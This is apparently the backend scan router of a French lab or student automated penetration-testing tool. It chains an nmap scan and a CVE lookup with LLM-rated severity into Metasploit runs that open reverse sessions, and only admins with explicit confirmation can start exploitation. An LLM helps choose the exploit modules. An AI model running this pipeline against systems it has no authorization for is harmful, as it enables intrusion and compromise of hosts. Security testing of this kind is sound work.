import uuid, asyncio, json, os, requests as req
from datetime import datetime
from typing import Optional
from fastapi import APIRouter, Depends, HTTPException, WebSocket, WebSocketDisconnect
from sqlalchemy.orm import Session
from database import get_db
from models import Scan, AuditLog, Notification, RemediationLog, ChatMessage
from schemas import LaunchScanRequest, ScanOut, UpdateRemediation, ChatRequest
from auth import get_current_user, decode_token

router = APIRouter(prefix="/api/scans", tags=["scans"])

OPENROUTER_URL = "https://openrouter.ai/api/v1/chat/completions"
LLM_MODEL      = "google/gemma-4-26b-a4b-it"
try:
    from dotenv import dotenv_values as _dv
    _env = _dv(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), ".env"))
    OPENROUTER_KEY = _env.get("OPENROUTER_API_KEY", "").strip()
except Exception:
    OPENROUTER_KEY = os.getenv("OPENROUTER_API_KEY", "").strip()

import re as _re_valid
def valid_target(t: str) -> bool:
    """Valide une cible : IP, nom de domaine ou URL (reproche #5 - validation de la cible)."""
    t = (t or "").strip()
    t = _re_valid.sub(r'^https?://', '', t)
    host = t.split('/')[0].split(':')[0]
    return bool(host) and len(host) <= 253 and bool(_re_valid.match(r'^[A-Za-z0-9._-]+$', host))

def log(db, event, actor, detail=None, success=True):
    db.add(AuditLog(event_type=event, actor_username=actor, detail=detail, success=success))
    db.commit()

_ws_connections: dict = {}
_scan_events: dict = {}

def emit_event(scan_id: str, event_type: str, agent: str = None, data: dict = None, output: str = None):
    event = {
        "type": event_type,
        "agent": agent,
        "data": data or {},
        "output": output,
        "ts": datetime.utcnow().isoformat()
    }
    if scan_id not in _scan_events:
        _scan_events[scan_id] = []
    _scan_events[scan_id].append(event)

def llm_call(system: str, user_msg: str) -> str:
    try:
        resp = req.post(
            OPENROUTER_URL,
            headers={
                "Authorization": f"Bearer {OPENROUTER_KEY}",
                "Content-Type": "application/json",
                "HTTP-Referer": "http://localhost:5173",
                "X-Title": "N.A.P.T"
            },
            json={
                "model": LLM_MODEL,
                "messages": [
                    {"role": "system", "content": system},
                    {"role": "user", "content": user_msg}
                ]
            },
            timeout=60
        )
        result = resp.json()
        if "error" in result:
            raise Exception(result["error"].get("message", "OpenRouter error"))
        return result["choices"][0]["message"]["content"]
    except Exception as e:
        return f"[LLM indisponible: {e}]"

@router.get("", response_model=list[ScanOut])
def list_scans(db: Session = Depends(get_db), user=Depends(get_current_user)):
    if user.role == "admin":
        return db.query(Scan).order_by(Scan.started_at.desc()).all()
    return db.query(Scan).filter(Scan.started_by_id == user.id).order_by(Scan.started_at.desc()).all()

@router.post("")
def launch_scan(data: LaunchScanRequest, db: Session = Depends(get_db), user=Depends(get_current_user)):
    # Validation de la cible AVANT tout traitement (reproche #5)
    if not valid_target(data.target):
        raise HTTPException(status_code=400, detail="Cible invalide : adresse IP ou nom de domaine attendu.")

    actor_username = user.username
    exploit_allowed = (user.role == "admin") and bool(getattr(data, "confirm_exploit", False))
    scan_id = str(uuid.uuid4())
    scan = Scan(id=scan_id, target=data.target, target_type=data.target_type,
                status="running", started_by_id=user.id)
    db.add(scan); db.commit()
    log(db, "scan_launched", user.username, f"Target: {data.target}")
    db.add(Notification(user_id=user.id, title="Scan lance",
        message=f"Scan de {data.target} en cours...", type="info", scan_id=scan_id))
    db.commit()
    _scan_events[scan_id] = []

    import threading, subprocess, re, sys

    def run_scan(sid, target):
        if target.startswith("http://") or target.startswith("https://"):
            from urllib.parse import urlparse
            parsed = urlparse(target)
            host = parsed.hostname or target
            port = parsed.port
        else:
            parts = target.split(":")
            host = parts[0]
            port = int(parts[1]) if len(parts) > 1 else None

        from database import SessionLocal
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "rag"))
        db2 = SessionLocal()

        cve_id, severity, cvss, summary = None, "low", "0.0", ""
        ports = []
        full_output = ""
        llm_analysis = ""
        exploit_result = ""
        findings = []          # multi-services : 1 entree par CVE detectee
        n_success = 0
        primary = None
        MAX_CIBLES = 6         # borne le temps total (anti-scan interminable)

        try:
            # AGENT 1: RECONNAISSANCE (sortie XML fiable + fallback regex - reproche #5)
            import xml.etree.ElementTree as ET
            emit_event(sid, "agent_start", "reconnaissance", {"label": "Reconnaissance", "target": host, "port": port})
            xml_path = f"/tmp/napt_nmap_{sid}.xml"
            # NAPT_PN_FIX : -Pn ignore le ping (cibles Docker/pare-feu qui bloquent le ping)
            nmap_cmd = ["nmap", "-sV", "-Pn", "-p", "21,22,23,25,53,80,110,111,135,139,143,443,445,512,513,514,993,995,1099,1433,1521,1524,2049,2121,3306,3389,3632,5432,5900,6000,6379,6667,6697,6699,8009,8080,8180,8443,8787", "-oX", xml_path, "--host-timeout", "180s", host]
            if port:
                nmap_cmd = ["nmap", "-sV", "-Pn", "-p", str(port), "-oX", xml_path, "--host-timeout", "90s", host]
            emit_event(sid, "agent_output", "reconnaissance", output=f"[NAPT_0]$ {' '.join(nmap_cmd)}")
            proc = subprocess.Popen(nmap_cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            nmap_lines = []
            for line in proc.stdout:
                line = line.rstrip()
                nmap_lines.append(line)
                emit_event(sid, "agent_output", "reconnaissance", output=line)
            proc.wait()
            full_output = "\n".join(nmap_lines)

            # Parsing XML natif (fiable)
            try:
                tree = ET.parse(xml_path)
                for p in tree.getroot().iter("port"):
                    st = p.find("state")
                    if st is not None and st.get("state") == "open":
                        svc = p.find("service")
                        service = svc.get("name") if svc is not None else ""
                        version = ""
                        if svc is not None:
                            version = " ".join(x for x in [svc.get("product"), svc.get("version")] if x)
                        ports.append({"port": p.get("portid"), "proto": p.get("protocol"),
                                      "service": service, "version": version.strip()})
            except Exception:
                # Fallback regex si le XML n'est pas disponible
                for line in nmap_lines:
                    m = re.match(r"\s*(\d+)/(\w+)\s+open\s+(\S+)\s*(.*)", line)
                    if m:
                        ports.append({"port": m.group(1), "proto": m.group(2),
                                      "service": m.group(3), "version": m.group(4).strip()})
            finally:
                try:
                    os.remove(xml_path)
                except Exception:
                    pass

            latency = None
            for line in nmap_lines:
                lm = re.search(r"\((\d+\.\d+s) latency\)", line)
                if lm:
                    latency = lm.group(1)
            emit_event(sid, "agent_result", "reconnaissance", {"host": host, "latency": latency, "ports": ports, "ports_count": len(ports)})
            emit_event(sid, "agent_complete", "reconnaissance")

            # AGENT 2: RAG LOOKUP (MULTI-SERVICES, avec seuil de confiance - reproche #3)
            emit_event(sid, "agent_start", "rag_lookup", {"label": "Recherche CVE"})
            SIM_MIN = 0.70
            if ports:
                from searcher import find_cve_for_service, get_remediation
                from service_cve import match_service_cve
                seen_cves = set()
                for svc in ports:
                    query_str = f"{svc['service']} {svc['version']}"
                    emit_event(sid, "agent_output", "rag_lookup", output=f"+ rag_query: {query_str}")
                    f_cve = f_sev = f_sum = None
                    f_cvss = 0.0
                    f_sim = 0.0
                    _det = match_service_cve(svc["service"], svc["version"])
                    if _det:
                        f_cve = _det["cve_id"]; f_sev = _det["severity"]
                        f_cvss = float(_det["cvss"]); f_sum = _det["text"]; f_sim = 1.0
                        emit_event(sid, "agent_output", "rag_lookup", output="  match direct (empreinte service) -> " + f_cve)
                    else:
                        cves = find_cve_for_service(svc["service"], svc["version"], limit=1)
                        if cves:
                            c = cves[0]
                            sim = float(c.get("score") or 0)
                            emit_event(sid, "agent_output", "rag_lookup", output=f"  similarite {round(sim, 3)} (seuil {SIM_MIN})")
                            if sim >= SIM_MIN:
                                f_cve = c.get("cve_id"); f_sev = c.get("severity", "low")
                                f_cvss = float(c.get("cvss") or c.get("cvss_score") or 0)
                                f_sum = c.get("text", ""); f_sim = sim
                    if f_cve and f_cve not in seen_cves:
                        seen_cves.add(f_cve)
                        reco = get_remediation(f_cve)
                        findings.append({
                            "svc": svc, "cve_id": f_cve, "severity": f_sev,
                            "cvss": str(f_cvss), "cvss_num": f_cvss,
                            "summary": (f_sum or "") + " || REMEDIATION: " + reco,
                            "sim": f_sim, "exploited": False, "module": None, "analysis": "",
                        })
                # trier par CVSS decroissant et borner le nombre de cibles
                findings.sort(key=lambda x: x["cvss_num"], reverse=True)
                findings = findings[:MAX_CIBLES]
                if findings:
                    emit_event(sid, "agent_result", "rag_lookup", {
                        "cve_id": findings[0]["cve_id"], "cvss": findings[0]["cvss"],
                        "severity": findings[0]["severity"], "similarity": round(findings[0]["sim"], 3),
                        "findings_count": len(findings),
                        "findings": [{"cve_id": f["cve_id"], "cvss": f["cvss"], "service": f["svc"]["service"]} for f in findings],
                    })
                    emit_event(sid, "agent_output", "rag_lookup", output=f"{len(findings)} CVE au-dessus du seuil : " + ", ".join(f["cve_id"] for f in findings))
                else:
                    emit_event(sid, "agent_output", "rag_lookup", output=f"Aucune CVE au-dessus du seuil ({SIM_MIN})")
            else:
                emit_event(sid, "agent_output", "rag_lookup", output="Aucun port ouvert")
            emit_event(sid, "agent_complete", "rag_lookup")

            # cible principale (compat base de donnees + cartes UI)
            primary = findings[0] if findings else None
            if primary:
                cve_id = primary["cve_id"]; severity = primary["severity"]
                cvss = primary["cvss"]; summary = primary["summary"]

            # AGENT 3: EVALUATION CVSS PAR GEMMA (chaque CVE detectee - reproche #1)
            emit_event(sid, "agent_start", "vulnerability_analysis", {"label": "Analyse de vulnerabilites"})
            if findings:
                from ai_cvss import evaluate_cvss
                for f in findings:
                    emit_event(sid, "agent_output", "vulnerability_analysis", output=f"+ Gemma evalue le CVSS de {f['cve_id']} sur {host}...")
                    _ev = evaluate_cvss(llm_call, host, ports, f["cve_id"], f["summary"], f["cvss"], f["severity"])
                    f["cvss"] = _ev["cvss"]; f["severity"] = _ev["severity"]
                    f["cvss_vector"] = _ev.get("cvss_vector", "")
                    f["analysis"] = _ev["analysis"]
                    for line in f["analysis"].split("\n"):
                        if line.strip():
                            emit_event(sid, "agent_output", "vulnerability_analysis", output=line)
                # re-trier apres evaluation Gemma, mettre a jour la cible principale
                findings.sort(key=lambda x: float(x["cvss"] or 0), reverse=True)
                primary = findings[0]
                cve_id = primary["cve_id"]; severity = primary["severity"]; cvss = primary["cvss"]
                llm_analysis = primary.get("analysis", "")
                emit_event(sid, "agent_result", "vulnerability_analysis", {
                    "cve_id": cve_id, "cvss": cvss, "severity": severity,
                    "cvss_vector": primary.get("cvss_vector", ""), "analysis": llm_analysis[:500],
                })
            else:
                emit_event(sid, "agent_output", "vulnerability_analysis", output="Pas de CVE a analyser - hote semble securise")
                emit_event(sid, "agent_result", "vulnerability_analysis", {"cve_id": None, "cvss": "0.0", "severity": "none", "analysis": "Aucune vulnerabilite critique."})
            emit_event(sid, "agent_complete", "vulnerability_analysis")

            # AGENT 4: EXPLOITATION (METASPLOIT - CHAQUE CVE detectee - reproche #2)
            emit_event(sid, "agent_start", "exploitation", {"label": "Exploitation"})
            if findings and not exploit_allowed:
                # NAPT_EXPLOIT_GATE (reserve #3)
                emit_event(sid, "agent_output", "exploitation",
                    output="Exploitation NON lancee : necessite le role administrateur et une confirmation explicite.")
                for f in findings:
                    f["exploited"] = False
                    f["module"] = None
                emit_event(sid, "agent_result", "exploitation", {
                    "module": None, "target": host, "success": False,
                    "exploited_count": 0, "total": len(findings),
                    "details": [{"cve_id": f["cve_id"], "module": None, "success": False} for f in findings],
                    "output": "Exploitation non confirmee par un administrateur.",
                })
            elif findings:
                log(db2, "exploitation_launched", actor_username,
                    f"Target {host} - {len(findings)} CVE(s): " + ", ".join(f["cve_id"] for f in findings))
                from msf_modules import get_msf_module, get_msf_payload
                import socket as _sock, select as _select, time as _time
                try:
                    _s = _sock.socket(_sock.AF_INET, _sock.SOCK_DGRAM)
                    _s.connect(("8.8.8.8", 80))
                    _lhost = _s.getsockname()[0]
                    _s.close()
                except Exception:
                    _lhost = "127.0.0.1"
                emit_event(sid, "agent_output", "exploitation", output="+ LHOST (adresse de retour) = " + _lhost)
                _ctx = "Services: " + ", ".join(p["service"] + " " + p["version"] for p in ports)
                exploit_blocks = []
                for f in findings:
                    _cve = f["cve_id"]
                    msf_module, _map_rport, _origin = get_msf_module(_cve, llm_call, _ctx)
                    if not msf_module:
                        emit_event(sid, "agent_output", "exploitation", output=f"[{_cve}] Aucun module Metasploit connu")
                        exploit_blocks.append(f"### {_cve}: pas de module")
                        continue
                    f["module"] = msf_module
                    _rport = _map_rport or f["svc"].get("port") or (ports[0]["port"] if ports else 445)
                    emit_event(sid, "agent_output", "exploitation", output=f"=== [{_cve}] Module ({_origin}): {msf_module}  RPORT={_rport} ===")
                    _pl = get_msf_payload(_cve)
                    msf_cmd = f"use {msf_module}; set RHOSTS {host}; set RPORT {_rport}; set LHOST {_lhost}; {('set PAYLOAD ' + _pl + '; ') if _pl else ''}set VERBOSE true; run -z; exit -y"
                    try:
                        msf_proc = subprocess.Popen(["sudo", "-H", "-u", "napt_msf", "--", "msfconsole", "-q", "-x", msf_cmd], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
                        msf_lines = []
                        msf_deadline = _time.time() + 180
                        while _time.time() < msf_deadline:
                            ready, _, _ = _select.select([msf_proc.stdout], [], [], 2.0)
                            if ready:
                                line = msf_proc.stdout.readline()
                                if not line:
                                    break
                                line = line.rstrip()
                                msf_lines.append(line)
                                emit_event(sid, "agent_output", "exploitation", output=line)
                            elif msf_proc.poll() is not None:
                                break
                        else:
                            msf_proc.kill()
                            emit_event(sid, "agent_output", "exploitation", output=f"[{_cve}] Timeout 180s - Metasploit arrete")
                        try:
                            msf_proc.stdout.close()
                        except Exception:
                            pass
                        _out = "\n".join(msf_lines)
                        _low = _out.lower()
                        _ok = ("session" in _low and "opened" in _low) or "meterpreter" in _low
                        f["exploited"] = _ok
                        if _ok:
                            n_success += 1
                        exploit_blocks.append(f"### {_cve} ({msf_module}) -> {'REUSSI' if _ok else 'echec'}\n" + _out[:1000])
                        emit_event(sid, "agent_output", "exploitation", output=(f"[{_cve}] EXPLOITATION REUSSIE - session ouverte" if _ok else f"[{_cve}] Exploitation non confirmee"))
                    except Exception as msf_err:
                        emit_event(sid, "agent_output", "exploitation", output=f"[{_cve}] Metasploit: {msf_err}")
                        exploit_blocks.append(f"### {_cve}: erreur {msf_err}")
                exploit_result = "\n\n".join(exploit_blocks)
                emit_event(sid, "agent_result", "exploitation", {
                    "module": findings[0].get("module"),
                    "target": host,
                    "success": n_success > 0,
                    "exploited_count": n_success,
                    "total": len(findings),
                    "details": [{"cve_id": f["cve_id"], "module": f.get("module"), "success": f["exploited"]} for f in findings],
                    "output": exploit_result[:300],
                })
                emit_event(sid, "agent_output", "exploitation", output=f"BILAN EXPLOITATION : {n_success}/{len(findings)} session(s) ouverte(s)")
            else:
                emit_event(sid, "agent_output", "exploitation", output="Pas de CVE - exploitation ignoree")
                emit_event(sid, "agent_result", "exploitation", {"module": None, "target": host, "success": False, "output": ""})
            emit_event(sid, "agent_complete", "exploitation")

            # AGENT 5: RAPPORT (consolide toutes les cibles)
            emit_event(sid, "agent_start", "report", {"label": "Generation du rapport"})
            emit_event(sid, "agent_output", "report", output="+ Consolidation du rapport...")
            for f in findings:
                _st = "exploite" if f["exploited"] else "detecte"
                emit_event(sid, "agent_output", "report", output=f"+ {f['cve_id']}  CVSS {f['cvss']}  {f['severity'].upper()}  [{_st}]")
            emit_event(sid, "agent_output", "report", output="+ Enregistrement en base...")
            _findings_txt = "\n".join(
                f"- {f['cve_id']} | CVSS {f['cvss']} | {f['severity']} | "
                f"{'EXPLOITE' if f['exploited'] else 'detecte'} | module {f.get('module') or '-'}"
                for f in findings
            )
            s = db2.query(Scan).filter(Scan.id == sid).first()
            if s:
                s.status = "completed"
                s.finished_at = datetime.utcnow()
                s.cve_id = cve_id
                s.severity = severity
                s.cvss_score = cvss
                s.client_summary = summary
                s.raw_output = (full_output
                                + "\n\n=== FINDINGS (" + str(len(findings)) + ") ===\n" + _findings_txt
                                + "\n\n=== LLM ANALYSIS (cible principale) ===\n" + llm_analysis
                                + "\n\n=== EXPLOIT ===\n" + exploit_result)
                db2.commit()
            emit_event(sid, "agent_output", "report", output=f"Rapport enregistre ({n_success}/{len(findings)} exploite(s))")
            emit_event(sid, "agent_complete", "report")
            emit_event(sid, "scan_complete", data={"cve_id": cve_id, "severity": severity, "cvss": cvss,
                                                   "exploited_count": n_success, "findings_count": len(findings)})

        except Exception as e:
            import traceback
            emit_event(sid, "agent_error", "report", data={"message": str(e)})
            s = db2.query(Scan).filter(Scan.id == sid).first()
            if s:
                s.status = "failed"
                s.raw_output = traceback.format_exc()
                db2.commit()
        finally:
            db2.close()

    threading.Thread(target=run_scan, args=(scan_id, data.target), daemon=True).start()
    return {"id": scan_id, "target": data.target, "status": "running", "started_at": scan.started_at.isoformat()}


@router.post("/{scan_id}/stop")
def stop_scan(scan_id: str, db: Session = Depends(get_db), user=Depends(get_current_user)):
    scan = db.query(Scan).filter(Scan.id == scan_id).first()
    if not scan:
        raise HTTPException(404, "Scan introuvable")
    scan.status = "stopped"
    scan.finished_at = datetime.utcnow()
    db.commit()
    log(db, "scan_stopped", user.username, f"{scan.target} - manually stopped")
    emit_event(scan_id, "stopped")
    return {"success": True}

@router.get("/nmap-network")
def scan_network(user=Depends(get_current_user)):
    # NAPT_NET_FIX : plage Docker + decouverte TCP (le ping est bloque par les conteneurs)
    import subprocess, re
    try:
        result = subprocess.run(["nmap", "-sn", "-PS21,22,80,139,445,3306,6667", "172.17.0.0/24", "--host-timeout", "8s"], capture_output=True, text=True, timeout=90)
        hosts = []
        for line in result.stdout.splitlines():
            ip_match = re.search(r"Nmap scan report for (.+)", line)
            if ip_match:
                hosts.append({"host": ip_match.group(1), "status": "up"})
        return {"network": "172.17.0.0/24", "hosts_found": len(hosts), "hosts": hosts, "raw": result.stdout}
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@router.get("/nmap-target")
def scan_target(host: str, user=Depends(get_current_user)):
    import subprocess, re
    if not valid_target(host):
        raise HTTPException(status_code=400, detail="Cible invalide")
    try:
        result = subprocess.run(["nmap", "-sV", "-Pn", "--top-ports", "100", "--host-timeout", "30s", host], capture_output=True, text=True, timeout=120)
        ports = []
        for line in result.stdout.splitlines():
            m = re.match(r'\s*(\d+/\w+)\s+(\w+)\s+(\S+)\s*(.*)', line)
            if m:
                ports.append({"port": m.group(1), "state": m.group(2), "service": m.group(3), "version": m.group(4).strip()})
        return {"target": host, "ports": ports, "raw": result.stdout}
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@router.get("/{scan_id}", response_model=ScanOut)
def get_scan(scan_id: str, db: Session = Depends(get_db), _=Depends(get_current_user)):
    scan = db.query(Scan).filter(Scan.id == scan_id).first()
    if not scan:
        raise HTTPException(404, "Scan introuvable")
    return scan

@router.patch("/{scan_id}/remediation")
def update_remediation(scan_id: str, data: UpdateRemediation, db: Session = Depends(get_db), user=Depends(get_current_user)):
    scan = db.query(Scan).filter(Scan.id == scan_id).first()
    if not scan:
        raise HTTPException(404, "Scan introuvable")
    old = scan.remediation_status
    scan.remediation_status = data.status
    db.commit()
    db.add(RemediationLog(scan_id=scan_id, old_status=old, new_status=data.status, changed_by=user.username, note=data.note))
    db.commit()
    log(db, "remediation_status_changed", user.username, f"Scan {scan.target} ({scan.cve_id or '?'}): {old} -> {data.status}")
    return {"success": True}

@router.post("/{scan_id}/chat")
def chat(scan_id: str, data: ChatRequest, db: Session = Depends(get_db), user=Depends(get_current_user)):
    scan = db.query(Scan).filter(Scan.id == scan_id).first()
    if not scan:
        raise HTTPException(404)
    db.add(ChatMessage(scan_id=scan_id, role="user", content=data.message))
    db.commit()
    reply = generate_reply(data.message, scan)
    db.add(ChatMessage(scan_id=scan_id, role="assistant", content=reply))
    db.commit()
    return {"reply": reply}

def generate_reply(question: str, scan) -> str:
    try:
        payload = {"model": "mistral", "prompt": f"Tu es un expert en securite. Scan: {scan.target}, CVE: {scan.cve_id}.\nQuestion: {question}", "stream": False}
        r = req.post("http://localhost:11434/api/generate", json=payload, timeout=30)
        return r.json().get("response", "")
    except Exception:
        return f"Concernant {scan.cve_id or 'cette vulnerabilite'} sur {scan.target}: Appliquer les patches de securite et verifier les configurations systeme."

@router.websocket("/{scan_id}/live")
async def ws_live(websocket: WebSocket, scan_id: str):
    token = websocket.query_params.get("token", "")
    payload = decode_token(token)
    if not payload.get("sub"):
        await websocket.close(code=1008)
        return
    await websocket.accept()
    if scan_id not in _ws_connections:
        _ws_connections[scan_id] = []
    _ws_connections[scan_id].append(websocket)
    sent_index = 0
    try:
        while True:
            events = _scan_events.get(scan_id, [])
            while sent_index < len(events):
                await websocket.send_text(json.dumps(events[sent_index]))
                sent_index += 1
            last_types = [e["type"] for e in events[-3:]] if events else []
            if any(t in last_types for t in ["scan_complete", "scan_failed", "stopped"]):
                break
            await asyncio.sleep(0.3)
    except WebSocketDisconnect:
        pass
    except Exception:
        pass
    finally:
        if scan_id in _ws_connections and websocket in _ws_connections[scan_id]:
            _ws_connections[scan_id].remove(websocket)
